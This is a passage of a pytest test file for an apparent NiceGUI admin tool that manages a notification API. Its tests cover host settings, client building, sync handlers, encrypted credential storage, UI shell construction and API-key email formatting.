"""
Tests for main.py

Note: NiceGUI UI components cannot be easily tested without a running server.
These tests focus on the business logic functions that can be tested in isolation.
"""

import asyncio
import json
import os
from contextlib import contextmanager
from dataclasses import dataclass
from types import SimpleNamespace
from unittest.mock import ANY, AsyncMock, MagicMock, Mock, patch

import httpx
import pytest
from sqlalchemy import inspect as sa_inspect

import main  # noqa: E402, F401 — triggers sys.modules['main'] registration
from app.api_client import HttpNotificationAPI, MockNotificationAPI
from app.config import DEFAULT_NON_PRODUCTION_ENVIRONMENTS, AppConfig
from app.crypto import EncryptionManager
from app.repository import UNASSIGNED_SERVICE_FILTER, DbSaltProvider
from app.ui import email_helpers, helpers, shell, sync_handlers
from app.ui import state as _st
from app.ui.pages import (
    api_key_service as page_api_key_service,
)
from app.ui.pages import (
    api_keys as page_api_keys,
)
from app.ui.pages import (
    bulk_send as page_bulk_send,
)
from app.ui.pages import (
    changelog as page_changelog,
)
from app.ui.pages import (
    comm_items as page_comm_items,
)
from app.ui.pages import (
    dashboard as page_dashboard,
)
from app.ui.pages import (
    inbound_numbers as page_inbound_numbers,
)
from app.ui.pages import (
    provider_details as page_provider_details,
)
from app.ui.pages import (
    send as page_send,
)
from app.ui.pages import (
    service_callbacks as page_service_callbacks,
)
from app.ui.pages import (
    services as page_services,
)
from app.ui.pages import (
    settings_page as page_settings,
)
from app.ui.pages import (
    sms_senders as page_sms_senders,
)
from app.ui.pages import (
    templates as page_templates,
)
from app.ui.pages import (
    users as page_users,
)


@pytest.mark.asyncio
async def test_ensure_default_hosts(initialized_db, mock_config):
    """Test that default hosts are set if they don't exist."""
    from app.repository import get_setting

    # Temporarily replace the config
    original_config = _st.config
    _st.config = mock_config

    try:
        # Clear any existing settings first
        from sqlalchemy import delete

        from app.db import get_session
        from app.models import Setting

        async with get_session() as session:
            await session.execute(delete(Setting))
            await session.commit()

        # Call the function
        await _st.ensure_default_hosts()

        # Verify settings were created
        for env, url in mock_config.api_hosts.items():
            setting_value = await get_setting(f"base_url_{env}")
            assert setting_value == url
    finally:
        _st.config = original_config


@pytest.mark.asyncio
async def test_ensure_default_hosts_existing(initialized_db, mock_config):
    """Test that existing host settings are not overwritten."""
    from app.repository import get_setting, set_setting

    original_config = _st.config
    _st.config = mock_config

    try:
        # Set an existing value
        await set_setting("base_url_development", "http://custom.test.com")

        # Call the function
        await _st.ensure_default_hosts()

        # Verify the existing value was not overwritten
        setting_value = await get_setting("base_url_development")
        assert setting_value == "http://custom.test.com"

        # But staging should be set to default
        staging_value = await get_setting("base_url_staging")
        assert staging_value == mock_config.api_hosts["staging"]
    finally:
        _st.config = original_config


@pytest.mark.asyncio
async def test_build_api_client_mock(initialized_db, mock_config):
    """Test building an API client with mock enabled."""

    original_config = _st.config
    _st.config = mock_config
    _st.config.use_mock_api = True

    try:
        api = await _st.build_api_client("development")
        assert isinstance(api, MockNotificationAPI)
    finally:
        _st.config = original_config


@pytest.mark.asyncio
async def test_build_api_client_http(initialized_db, mock_config, mock_encryption):
    """Test building an HTTP API client."""
    from app.repository import set_secure_setting, set_setting

    original_config = _st.config
    original_encryption = _st.encryption
    _st.config = mock_config
    _st.config.use_mock_api = False
    _st.encryption = mock_encryption

    try:
        # Set up required settings
        await set_setting("base_url_development", "http://api.test.com")
        await set_secure_setting("basic_username_development", "testuser", mock_encryption)
        await set_secure_setting("basic_password_development", "testpass", mock_encryption)

        api = await _st.build_api_client("development")
        assert isinstance(api, HttpNotificationAPI)
        assert api.base_url == "http://api.test.com"
    finally:
        _st.config = original_config
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_build_api_client_missing_url(initialized_db, mock_config):
    """Test that build_api_client raises error when URL is missing."""

    original_config = _st.config
    _st.config = AppConfig(
        master_key="test-key",
        api_hosts={},
        use_mock_api=False,
        database_path=":memory:",
        max_concurrency=5,
    )

    try:
        with pytest.raises(RuntimeError, match="Base URL missing"):
            await _st.build_api_client("nonexistent")
    finally:
        _st.config = original_config


@pytest.mark.asyncio
async def test_build_api_client_remaps_db_url(initialized_db, mock_config, mock_encryption):
    """Test that build_api_client remaps localhost in DB URLs when CONTAINER_HOST is set."""
    from app.repository import set_secure_setting, set_setting

    original_config = _st.config
    original_encryption = _st.encryption
    _st.config = AppConfig(
        master_key=mock_config.master_key,
        api_hosts={"local": "http://localhost:6011"},
        use_mock_api=False,
        database_path=mock_config.database_path,
        max_concurrency=5,
        container_host="host.docker.internal",
    )
    _st.encryption = mock_encryption

    try:
        await set_setting("base_url_local", "http://localhost:6011")
        await set_secure_setting("basic_username_local", "user", mock_encryption)
        await set_secure_setting("basic_password_local", "pass", mock_encryption)

        api = await _st.build_api_client("local")
        assert isinstance(api, HttpNotificationAPI)
        assert api.base_url == "http://host.docker.internal:6011"
    finally:
        _st.config = original_config
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_refresh_status_badge(initialized_db, mock_config):
    """Test refreshing the status badge."""

    original_config = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.config.use_mock_api = True

    # Create a mock badge
    mock_badge = MagicMock()
    mock_badge.text = ""
    mock_badge.props = MagicMock()

    # Create a mock state
    @dataclass
    class TestState:
        environment: str
        api_status: str = "unknown"
        sync_message: str = ""
        dev_only_mode: bool = True
        enabled_sync_environments: set = None

        def __post_init__(self):
            if self.enabled_sync_environments is None:
                self.enabled_sync_environments = {"development"}

    _st.state = TestState(environment="development")

    try:
        await _st.refresh_status_badge(mock_badge)

        # Mock mode never reports "Online", so sample data isn't mistaken for a live API.
        assert _st.state.api_status == "mock"
        assert mock_badge.text == "API Status: Mock"
        mock_badge.props.assert_called_once_with("color=orange")
    finally:
        _st.config = original_config
        _st.state = original_state


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("healthy", "status", "color"),
    [(True, "online", "green"), (False, "offline", "red")],
)
async def test_refresh_status_badge_real_api(initialized_db, mock_config, healthy, status, color):
    """Test refreshing the status badge against a real (non-mock) API."""

    original_config = _st.config
    original_state = _st.state

    mock_config.use_mock_api = False
    _st.config = mock_config

    mock_badge = MagicMock()
    mock_badge.text = ""
    mock_badge.props = MagicMock()

    @dataclass
    class TestState:
        environment: str
        api_status: str = "unknown"
        sync_message: str = ""
        dev_only_mode: bool = True
        enabled_sync_environments: set = None

        def __post_init__(self):
            if self.enabled_sync_environments is None:
                self.enabled_sync_environments = {"development"}

    _st.state = TestState(environment="development")

    try:
        # Mock build_api_client to return an API with the given healthcheck result
        with patch.object(_st, "build_api_client") as mock_build:
            mock_api = AsyncMock()
            mock_api.healthcheck = AsyncMock(return_value=healthy)
            mock_build.return_value = mock_api

            await _st.refresh_status_badge(mock_badge)

            assert _st.state.api_status == status
            assert mock_badge.text == f"API Status: {status.title()}"
            mock_badge.props.assert_called_once_with(f"color={color}")
    finally:
        _st.config = original_config
        _st.state = original_state


@pytest.mark.asyncio
async def test_handle_full_sync(initialized_db, mock_config):
    """Test the full sync handler."""

    original_config = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.config.use_mock_api = True

    @dataclass
    class TestState:
        environment: str
        api_status: str = "unknown"
        sync_message: str = ""
        dev_only_mode: bool = True
        enabled_sync_environments: set = None

        def __post_init__(self):
            if self.enabled_sync_environments is None:
                self.enabled_sync_environments = {"development"}

    _st.state = TestState(environment="development")

    mock_status_badge = MagicMock()
    mock_status_badge.text = ""
    mock_status_badge.props = MagicMock()

    mock_sync_label = MagicMock()
    mock_sync_label.text = ""

    try:
        result = await sync_handlers.handle_full_sync(mock_status_badge, mock_sync_label)

        # Verify sync messages were set
        assert mock_sync_label.text == "Sync complete"
        assert result is True
    finally:
        _st.config = original_config
        _st.state = original_state


@pytest.mark.asyncio
async def test_save_base_urls(initialized_db):
    """Test saving base URLs."""
    from app.repository import get_setting

    # Create mock inputs
    mock_inputs = {
        "dev": MagicMock(value="http://dev.new.com"),
        "prod": MagicMock(value="http://prod.new.com"),
        "empty": MagicMock(value=""),
    }

    # Mock ui.notify to avoid NiceGUI context issues
    with patch("app.ui.pages.settings_page.ui.notify"):
        await page_settings.save_base_urls(mock_inputs)

    # Verify non-empty values were saved
    assert await get_setting("base_url_dev") == "http://dev.new.com"
    assert await get_setting("base_url_prod") == "http://prod.new.com"
    # Empty value should not be saved
    assert await get_setting("base_url_empty") is None


@pytest.mark.asyncio
async def test_save_admin_auth(initialized_db, mock_encryption):
    """Test saving admin authentication."""
    from app.repository import get_secure_setting

    original_encryption = _st.encryption
    _st.encryption = mock_encryption

    try:
        # Create mock auth inputs
        mock_auth_inputs = {
            "dev": {
                "user": MagicMock(value="devuser"),
                "pass": MagicMock(value="devpass"),
            },
            "prod": {"user": MagicMock(value=""), "pass": MagicMock(value="prodpass")},
        }

        # Mock ui.notify to avoid NiceGUI context issues
        with patch("app.ui.pages.settings_page.ui.notify"):
            await page_settings.save_admin_auth(mock_auth_inputs)

        # Verify only complete pairs were saved
        dev_user = await get_secure_setting("basic_username_dev", mock_encryption)
        dev_pass = await get_secure_setting("basic_password_dev", mock_encryption)
        assert dev_user == "devuser"
        assert dev_pass == "devpass"

        # Prod should not be saved (incomplete pair)
        prod_user = await get_secure_setting("basic_username_prod", mock_encryption)
        assert prod_user is None
    finally:
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_save_local_key_success(initialized_db, mock_encryption):
    """Test saving a local API key."""
    from app.repository import list_local_keys

    original_encryption = _st.encryption
    _st.encryption = mock_encryption

    try:
        # Mock ui.notify and render_local_keys.refresh()
        with (
            patch("app.ui.pages.settings_page.ui.notify"),
            patch.object(page_settings, "render_local_keys", create=True) as mock_render,
        ):
            mock_render.refresh = AsyncMock()

            await page_settings.save_local_key("dev", "svc-1", "Test Key", "secret123", "normal")

            # Verify key was saved
            keys = await list_local_keys(service_id="svc-1", environment="dev")
            assert len(keys) == 1
            assert keys[0].key_name == "Test Key"
            assert keys[0].key_type == "normal"
    finally:
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_save_local_key_missing_params(initialized_db, mock_encryption):
    """Test that save_local_key rejects missing parameters."""

    original_encryption = _st.encryption
    _st.encryption = mock_encryption

    try:
        # Mock ui.notify and render_local_keys.refresh()
        with (
            patch("app.ui.pages.settings_page.ui.notify"),
            patch.object(page_settings, "render_local_keys", create=True) as mock_render,
        ):
            mock_render.refresh = AsyncMock()

            # Should not raise error, just notify user
            await page_settings.save_local_key(None, "svc-1", "name", "secret", "normal")
            await page_settings.save_local_key("dev", None, "name", "secret", "normal")
            await page_settings.save_local_key("dev", "svc-1", "", "secret", "normal")
            await page_settings.save_local_key("dev", "svc-1", "name", "", "normal")

            # Verify no keys were saved
            from app.repository import list_local_keys

            keys = await list_local_keys()
            assert len(keys) == 0
    finally:
        _st.encryption = original_encryption


def test_metric_card():
    """Test the metric_card helper function."""

    # This function creates UI elements, so we just verify it doesn't crash
    # when called (we can't easily test the UI output without NiceGUI running)
    with patch("app.ui.helpers.ui.card") as mock_card:
        mock_card.return_value.__enter__ = Mock(return_value=None)
        mock_card.return_value.__exit__ = Mock(return_value=None)

        with patch("app.ui.shell.ui.label"):
            helpers.metric_card("Test Title", 42)

            # Verify card was created
            assert mock_card.called


def test_app_state_creation():
    """Test AppState dataclass creation."""
    from app.ui.state import AppState

    state = AppState(environment="test")
    assert state.environment == "test"
    assert state.api_status == "unknown"
    assert state.sync_message == ""

    state2 = AppState(environment="prod", api_status="online", sync_message="Syncing...")
    assert state2.environment == "prod"
    assert state2.api_status == "online"
    assert state2.sync_message == "Syncing..."


def test_get_copyable_fields():
    """Test extraction of copy-enabled fields from table rows."""

    assert helpers.get_copyable_fields([]) == []
    assert helpers.get_copyable_fields([{"id": "svc-1", "name": "Service", "active": True}]) == [
        "id",
        "name",
    ]


@pytest.mark.asyncio
async def test_startup_function(initialized_db, mock_config):
    """Test the startup function by calling ensure_default_hosts directly."""

    original_config = _st.config
    _st.config = mock_config

    try:
        # The startup function is decorated, so test its components directly
        # Test create_all
        from app.db import create_all

        await create_all()

        # Test ensure_default_hosts
        await _st.ensure_default_hosts()

        # Verify ensure_default_hosts worked (settings should exist)
        from app.repository import get_setting

        for env in mock_config.api_hosts.keys():
            setting = await get_setting(f"base_url_{env}")
            assert setting is not None
    finally:
        _st.config = original_config


@pytest.mark.parametrize("use_mock_api", [True, False])
def test_build_shell(use_mock_api, monkeypatch):
    """Test build_shell creates the UI structure."""
    monkeypatch.setattr(_st.config, "use_mock_api", use_mock_api)

    # Mock all UI components to avoid NiceGUI context issues
    with (
        patch("app.ui.shell.ui.left_drawer") as mock_drawer,
        patch("app.ui.shell.ui.header") as mock_header,
        patch("app.ui.shell.ui.row") as mock_row,
        patch("app.ui.shell.ui.badge") as mock_badge,
        patch("app.ui.shell.ui.label") as mock_label,
        patch("app.ui.shell.ui.button") as mock_button,
        patch("app.ui.shell.ui.dark_mode") as mock_dark_mode,
        patch("app.ui.shell.ui.link") as mock_link,
        patch("app.ui.shell.ui.tooltip") as mock_tooltip,
        patch("app.ui.shell.get_version", return_value="9.8.7"),
        patch("app.ui.shell.ui.select") as mock_select,
        patch("app.ui.shell.ui.dropdown_button") as mock_dropdown,
        patch("app.ui.shell.ui.checkbox") as mock_checkbox,
    ):
        # Set up the mock context managers
        mock_drawer_obj = MagicMock()
        mock_drawer_obj.__enter__ = Mock(return_value=None)
        mock_drawer_obj.__exit__ = Mock(return_value=None)
        mock_drawer_obj.toggle = MagicMock()
        mock_drawer_obj.props = MagicMock(return_value=mock_drawer_obj)
        mock_drawer_obj.classes = MagicMock(return_value=mock_drawer_obj)
        mock_drawer.return_value = mock_drawer_obj

        mock_header_obj = MagicMock()
        mock_header_obj.__enter__ = Mock(return_value=None)
        mock_header_obj.__exit__ = Mock(return_value=None)
        mock_header_obj.classes = MagicMock(return_value=mock_header_obj)
        mock_header.return_value = mock_header_obj

        mock_row_obj = MagicMock()
        mock_row_obj.__enter__ = Mock(return_value=None)
        mock_row_obj.__exit__ = Mock(return_value=None)
        mock_row_obj.classes = MagicMock(return_value=mock_row_obj)
        mock_row.return_value = mock_row_obj

        mock_badge_obj = MagicMock()
        mock_badge.return_value = mock_badge_obj

        mock_label_obj = MagicMock()
        mock_label_obj.classes = MagicMock(return_value=mock_label_obj)
        mock_label.return_value = mock_label_obj

        mock_button_obj = MagicMock()
        mock_button_obj.props = MagicMock(return_value=mock_button_obj)
        mock_button.return_value = mock_button_obj

        mock_dark_mode.return_value = MagicMock()

        mock_select_obj = MagicMock()
        mock_select_obj.classes = MagicMock(return_value=mock_select_obj)
        mock_select_obj.on_value_change = MagicMock()
        mock_select.return_value = mock_select_obj

        mock_dropdown_obj = MagicMock()
        mock_dropdown_obj.__enter__ = Mock(return_value=None)
        mock_dropdown_obj.__exit__ = Mock(return_value=None)
        mock_dropdown_obj.props = MagicMock(return_value=mock_dropdown_obj)
        mock_dropdown.return_value = mock_dropdown_obj

        mock_checkbox_obj = MagicMock()
        mock_checkbox_obj.on_value_change = MagicMock()
        mock_checkbox.return_value = mock_checkbox_obj

        # Call build_shell
        result = shell.build_shell()

        # Verify it returns a tuple
        assert isinstance(result, tuple)
        assert len(result) == 5  # status_badge, sync_label, refresh_button, dark_mode, theme_button

        # The header shows the running version, linked to the What's New page.
        mock_link.assert_any_call("v9.8.7", shell.CHANGELOG_ROUTE)
        mock_tooltip.assert_any_call("What's new in this version")

        # A mock-API indicator appears in the header only when mock mode is on.
        mock_badge_texts = [c.args[0] for c in mock_badge.call_args_list if c.args[0] == "MOCK API"]
        if use_mock_api:
            assert mock_badge_texts == ["MOCK API"]
            mock_tooltip.assert_any_call(shell.MOCK_API_TOOLTIP)
            assert mock_tooltip.call_count == 2
        else:
            assert mock_badge_texts == []
            mock_tooltip.assert_called_once_with("What's new in this version")

        # Sync Settings checkboxes use short environment names, one per configured host.
        checkbox_labels = [c.args[0] for c in mock_checkbox.call_args_list]
        assert checkbox_labels == [shell.short_env_label(env) for env in _st.config.api_hosts]

        # View Envs picker keeps environment keys as values but shows short labels.
        view_env_options = mock_select.call_args.args[0]
        assert view_env_options == {env: shell.short_env_label(env) for env in _st.config.api_hosts}


@pytest.mark.parametrize(
    ("env", "expected"),
    [
        ("development", "dev"),
        ("production", "prod"),
        (" Production ", "prod"),
        ("dev", "dev"),
        ("perf", "perf"),
        ("staging", "stag"),
        ("local", "local"),
    ],
)
def test_short_env_label(env, expected):
    assert shell.short_env_label(env) == expected


def test_changelog_route_is_in_nav_and_titles():
    hrefs = [item.href for _, items in shell.NAV_SECTIONS for item in items]
    assert shell.CHANGELOG_ROUTE in hrefs
    assert shell.PAGE_TITLES[shell.CHANGELOG_ROUTE] == "What's New"


def test_module_level_initialization():
    """Test that module-level objects are initialized correctly."""

    # Verify global objects exist
    assert _st.config is not None
    assert isinstance(_st.config, AppConfig)

    assert _st.encryption is not None
    assert isinstance(_st.encryption, EncryptionManager)

    assert _st.state is not None
    assert hasattr(_st.state, "environment")
    assert hasattr(_st.state, "api_status")
    assert hasattr(_st.state, "sync_message")


@pytest.mark.asyncio
async def test_integration_full_workflow(initialized_db, mock_config, mock_encryption):
    """Integration test simulating a full workflow."""
    from app.repository import get_setting

    original_config = _st.config
    original_encryption = _st.encryption
    _st.config = mock_config
    _st.encryption = mock_encryption

    try:
        # 1. Initialize default hosts
        await _st.ensure_default_hosts()

        # 2. Verify hosts were set
        for env in mock_config.api_hosts.keys():
            url = await get_setting(f"base_url_{env}")
            assert url == mock_config.api_hosts[env]

        # 3. Build API client
        api = await _st.build_api_client("development")
        assert api is not None

        # 4. Test healthcheck would work
        result = await api.healthcheck()
        assert result is True  # MockNotificationAPI always returns True

        # Integration test passes
        assert True
    finally:
        _st.config = original_config
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_handle_full_sync_only_syncs_enabled_envs(initialized_db, mock_config):
    """Test that sync only runs for environments in enabled_sync_environments."""

    original_config = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.config.use_mock_api = True

    @dataclass
    class TestState:
        environment: str
        view_environments: list = None
        api_status: str = "unknown"
        sync_message: str = ""
        dev_only_mode: bool = True
        enabled_sync_environments: set = None

        def __post_init__(self):
            if self.enabled_sync_environments is None:
                self.enabled_sync_environments = {"development"}
            if self.view_environments is None:
                self.view_environments = []

    # Only development is enabled
    _st.state = TestState(environment="staging")

    mock_status_badge = MagicMock()
    mock_status_badge.props = MagicMock()
    mock_sync_label = MagicMock()
    mock_sync_label.text = ""

    try:
        result = await sync_handlers.handle_full_sync(mock_status_badge, mock_sync_label)

        # Sync completes for the enabled environment (development)
        assert mock_sync_label.text == "Sync complete"
        assert result is True
    finally:
        _st.config = original_config
        _st.state = original_state


@pytest.mark.asyncio
async def test_handle_full_sync_dev_only_mode_allows_dev(initialized_db, mock_config):
    """Test that enabled_sync_environments allows syncing enabled environments."""

    original_config = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.config.use_mock_api = True

    @dataclass
    class TestState:
        environment: str
        view_environments: list = None
        api_status: str = "unknown"
        sync_message: str = ""
        dev_only_mode: bool = True
        enabled_sync_environments: set = None

        def __post_init__(self):
            if self.enabled_sync_environments is None:
                self.enabled_sync_environments = {"development"}
            if self.view_environments is None:
                self.view_environments = []

    _st.state = TestState(environment="development")

    mock_status_badge = MagicMock()
    mock_status_badge.props = MagicMock()
    mock_sync_label = MagicMock()
    mock_sync_label.text = ""

    try:
        result = await sync_handlers.handle_full_sync(mock_status_badge, mock_sync_label)

        # Verify sync completed
        assert mock_sync_label.text == "Sync complete"
        assert result is True
    finally:
        _st.config = original_config
        _st.state = original_state


@pytest.mark.asyncio
async def test_handle_full_sync_multiple_envs_enabled(initialized_db, mock_config):
    """Test that adding environments to enabled_sync_environments syncs all of them."""

    original_config = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.config.use_mock_api = True

    @dataclass
    class TestState:
        environment: str
        view_environments: list = None
        api_status: str = "unknown"
        sync_message: str = ""
        dev_only_mode: bool = False
        enabled_sync_environments: set = None

        def __post_init__(self):
            if self.enabled_sync_environments is None:
                self.enabled_sync_environments = {"development", "staging"}
            if self.view_environments is None:
                self.view_environments = []

    _st.state = TestState(environment="staging")

    mock_status_badge = MagicMock()
    mock_status_badge.props = MagicMock()
    mock_sync_label = MagicMock()
    mock_sync_label.text = ""

    try:
        result = await sync_handlers.handle_full_sync(mock_status_badge, mock_sync_label)

        # Verify sync completed - may show partial success if not all envs work
        assert "Sync complete" in mock_sync_label.text
        assert result is True
    finally:
        _st.config = original_config
        _st.state = original_state


# Helper: SharedTestState used by multiple tests below
@dataclass
class SharedTestState:
    environment: str
    api_status: str = "unknown"
    sync_message: str = ""
    dev_only_mode: bool = True
    enabled_sync_environments: set = None
    view_environments: list = None

    def __post_init__(self):
        if self.enabled_sync_environments is None:
            self.enabled_sync_environments = {"development"}
        if self.view_environments is None:
            self.view_environments = []


# ===================================================================
# Pure helper function tests
# ===================================================================


class TestSuppressGzipCloseError:
    """Tests for _suppress_gzip_close_error."""

    def test_suppresses_gzip_valueerror(self):
        import gzip

        args = MagicMock(spec=["exc_type", "exc_value", "exc_traceback", "object"])
        args.exc_value = ValueError("I/O operation on closed file")
        args.object = gzip.GzipFile(fileobj=MagicMock())

        result = shell._suppress_gzip_close_error(args)
        assert result is None

    def test_passes_through_non_valueerror(self):
        args = MagicMock(spec=["exc_type", "exc_value", "exc_traceback", "object"])
        args.exc_value = RuntimeError("something else")
        args.object = MagicMock()

        with patch.object(shell, "_original_unraisablehook") as mock_hook:
            shell._suppress_gzip_close_error(args)
            mock_hook.assert_called_once_with(args)

    def test_passes_through_valueerror_not_gzipfile(self):
        args = MagicMock(spec=["exc_type", "exc_value", "exc_traceback", "object"])
        args.exc_value = ValueError("I/O operation on closed file")
        args.object = "not a gzip file"

        with patch.object(shell, "_original_unraisablehook") as mock_hook:
            shell._suppress_gzip_close_error(args)
            mock_hook.assert_called_once_with(args)


class TestSafeClientDelete:
    """Tests for _safe_client_delete."""

    def test_successful_delete(self):
        mock_self = MagicMock()
        with patch.object(shell, "_original_client_delete") as mock_delete:
            shell._safe_client_delete(mock_self)
            mock_delete.assert_called_once_with(mock_self)

    def test_keyerror_sets_deleted(self):
        mock_self = MagicMock()
        mock_self.id = "test-id"
        with patch.object(shell, "_original_client_delete", side_effect=KeyError("already deleted")):
            shell._safe_client_delete(mock_self)
            assert mock_self._deleted is True

    async def test_keyerror_releases_connected_waiters(self):
        # The original delete() pulses _connected after the line that raises, so the
        # patch must do it; otherwise `await client.connected()` callers hang forever.
        mock_self = MagicMock()
        mock_self._connected = asyncio.Event()
        waiter = asyncio.create_task(mock_self._connected.wait())
        await asyncio.sleep(0)
        with patch.object(shell, "_original_client_delete", side_effect=KeyError("already deleted")):
            shell._safe_client_delete(mock_self)
        await asyncio.wait_for(waiter, timeout=1)
        assert not mock_self._connected.is_set()


class TestAppStateViewEnvironmentsFallback:
    """Test AppState view_environments fallback to empty list (all)."""

    def test_none_view_environments_defaults_to_empty(self):
        from app.ui.state import AppState

        st = AppState(environment="dev", view_environments=None)
        assert st.view_environments == []

    def test_default_view_environments_is_empty(self):
        from app.ui.state import AppState

        st = AppState(environment="dev")
        assert st.view_environments == []


class TestCheckApiOnline:
    """Test check_api_online function."""

    async def test_returns_true_for_mock_api(self):
        from app.ui import state as _st

        original_use_mock = _st.config.use_mock_api
        try:
            _st.config.use_mock_api = True
            result = await _st.check_api_online("dev")
            assert result is True
        finally:
            _st.config.use_mock_api = original_use_mock

    async def test_returns_false_on_connection_error(self):
        from app.ui import state as _st

        original_use_mock = _st.config.use_mock_api
        original_hosts = _st.config.api_hosts.copy()
        try:
            _st.config.use_mock_api = False
            _st.config.api_hosts = {"bad": "http://localhost:99999"}
            result = await _st.check_api_online("bad")
            assert result is False
        finally:
            _st.config.use_mock_api = original_use_mock
            _st.config.api_hosts = original_hosts


class TestNormalizeEmailEnv:
    def test_development_maps_to_dev(self):
        assert email_helpers._normalize_email_env("development") == "dev"

    def test_production_maps_to_prod(self):
        assert email_helpers._normalize_email_env("production") == "prod"

    def test_other_passes_through(self):
        assert email_helpers._normalize_email_env("staging") == "staging"
        assert email_helpers._normalize_email_env("dev") == "dev"


class TestFormatEmailEnvLabel:
    def test_prod_returns_production(self):
        assert email_helpers._format_email_env_label("prod") == "Production"
        assert email_helpers._format_email_env_label("production") == "Production"

    def test_other_returns_title_case(self):
        assert email_helpers._format_email_env_label("dev") == "Dev"
        assert email_helpers._format_email_env_label("staging") == "Staging"


class TestResolveEmailEndpoints:
    def test_known_env(self):
        public_url, private_url = email_helpers._resolve_email_endpoints("dev")
        assert public_url == "https://dev-api.va.gov/vanotify"
        assert private_url == "https://dev.api.notifications.va.gov"

    def test_unknown_env_with_config_fallback(self):
        original_config = _st.config
        _st.config = AppConfig(
            master_key="k",
            api_hosts={"custom": "http://custom.test.com/"},
            use_mock_api=True,
            database_path=":memory:",
            max_concurrency=5,
        )
        try:
            public_url, private_url = email_helpers._resolve_email_endpoints("custom")
            assert public_url == private_url
            assert public_url == "http://custom.test.com"
        finally:
            _st.config = original_config

    def test_unknown_env_no_config_raises(self):
        original_config = _st.config
        _st.config = AppConfig(
            master_key="k",
            api_hosts={},
            use_mock_api=True,
            database_path=":memory:",
            max_concurrency=5,
        )
        try:
            with pytest.raises(ValueError, match="No email endpoints configured"):
                email_helpers._resolve_email_endpoints("nonexistent")
        finally:
            _st.config = original_config


class TestFormatExpiryDate:
    def test_empty_returns_unknown(self):
        assert email_helpers._format_expiry_date("") == "unknown"
        assert email_helpers._format_expiry_date(None) == "unknown"

    def test_iso_date_splits(self):
        assert email_helpers._format_expiry_date("2025-01-15T12:00:00Z") == "2025-01-15"
        assert email_helpers._format_expiry_date("2025-01-15") == "2025-01-15"


class TestSelectLatestKey:
    def test_single_match(self):
        keys = [{"name": "key1", "created_at": "2025-01-01"}]
        assert email_helpers._select_latest_key(keys, "key1") == keys[0]

    def test_multiple_matches_returns_latest(self):
        keys = [
            {"name": "key1", "created_at": "2025-01-01"},
            {"name": "key1", "created_at": "2025-06-01"},
            {"name": "key2", "created_at": "2025-12-01"},
        ]
        result = email_helpers._select_latest_key(keys, "key1")
        assert result["created_at"] == "2025-06-01"

    def test_no_match_raises(self):
        with pytest.raises(ValueError, match="No keys found"):
            email_helpers._select_latest_key([{"name": "other"}], "missing")


class TestBuildKeyEmail:
    def test_contains_key_parts(self):
        created_key = {
            "name": "my-key",
            "id": "key-id-123",
            "expiry_date": "2025-12-31T00:00:00Z",
        }
        result = email_helpers._build_key_email("secret-abc", created_key, "dev", "My Service", "svc-1")
        assert "secret-abc" in result
        assert "my-key" in result
        assert "key-id-123" in result
        assert "2025-12-31" in result
        assert "My Service" in result
        assert "svc-1" in result
        assert "Dev Details" in result


class TestBuildEnvSection:
    def test_contains_env_parts(self):
        created_key = {
            "name": "my-key",
            "id": "key-id-123",
            "expiry_date": "2025-12-31T00:00:00Z",
        }
        result = email_helpers._build_env_section("dev", "secret-abc", created_key, "My Service", "svc-1")
        assert "secret-abc" in result
        assert "my-key" in result
        assert "2025-12-31" in result
        assert "My Service" in result
        assert "svc-1" in result
        assert "Dev Details" in result
        assert "dev.api.notifications.va.gov" in result


class TestBuildMultiEnvKeyEmail:
    def test_single_env(self):
        env_keys = [
            {
                "env": "dev",
                "secret": "secret-dev",
                "service_id": "svc-dev-1",
                "created_key": {
                    "name": "dev-app-key",
                    "id": "key-dev-123",
                    "expiry_date": "2025-12-31",
                },
            }
        ]
        result = email_helpers._build_multi_env_key_email(env_keys, "My Service")
        assert "secret-dev" in result
        assert "dev-app-key" in result
        assert "Dev Details" in result
        assert "My Service" in result
        assert "svc-dev-1" in result
        assert "Please confirm receipt" in result

    def test_multi_env(self):
        env_keys = [
            {
                "env": "dev",
                "secret": "secret-dev",
                "service_id": "svc-dev-1",
                "created_key": {
                    "name": "dev-app-key",
                    "id": "key-dev-123",
                    "expiry_date": "2025-12-31",
                },
            },
            {
                "env": "staging",
                "secret": "secret-staging",
                "service_id": "svc-staging-2",
                "created_key": {
                    "name": "staging-app-key",
                    "id": "key-staging-456",
                    "expiry_date": "2025-12-31",
                },
            },
            {
                "env": "prod",
                "secret": "secret-prod",
                "service_id": "svc-prod-3",
                "created_key": {
                    "name": "prod-app-key",
                    "id": "key-prod-789",
                    "expiry_date": "2025-12-31",
                },
            },
        ]
        result = email_helpers._build_multi_env_key_email(
            env_keys, "My Service", template=email_helpers.EmailTemplate.NEW_SERVICE
        )
        # Verify all env sections are present
        assert "Dev Details" in result
        assert "secret-dev" in result
        assert "svc-dev-1" in result
        assert "Staging Details" in result
        assert "secret-staging" in result
        assert "svc-staging-2" in result
        assert "Production Details" in result
        assert "secret-prod" in result
        assert "svc-prod-3" in result
        # Verify service info appears
        assert "My Service" in result
        # Verify common parts
        assert "Please confirm receipt" in result
        # New service template includes endpoints
        assert "api.notifications.va.gov" in result

    def test_key_rotation_template_omits_endpoints(self):
        env_keys = [
            {
                "env": "dev",
                "secret": "secret-dev",
                "service_id": "svc-dev-1",
                "created_key": {
                    "name": "dev-app-key",
                    "id": "key-dev-123",
                    "expiry_date": "2025-12-31",
                },
            }
        ]
        result = email_helpers._build_multi_env_key_email(
            env_keys, "My Service", template=email_helpers.EmailTemplate.KEY_ROTATION
        )
        assert "secret-dev" in result
        assert "dev-app-key" in result
        assert "Dev Details" in result
        assert "My Service" in result
        # Key rotation template omits endpoint URLs
        assert "api.notifications.va.gov" not in result
        assert "dev-api.va.gov/vanotify" not in result
        assert "VA Notify Endpoints" not in result
        # Key rotation template has same intro as new key template
        assert "API key(s)" in result


class TestBuildEnvSectionWithEndpoints:
    def test_include_endpoints_true(self):
        created_key = {"name": "my-key", "id": "key-123", "expiry_date": "2025-12-31"}
        result = email_helpers._build_env_section(
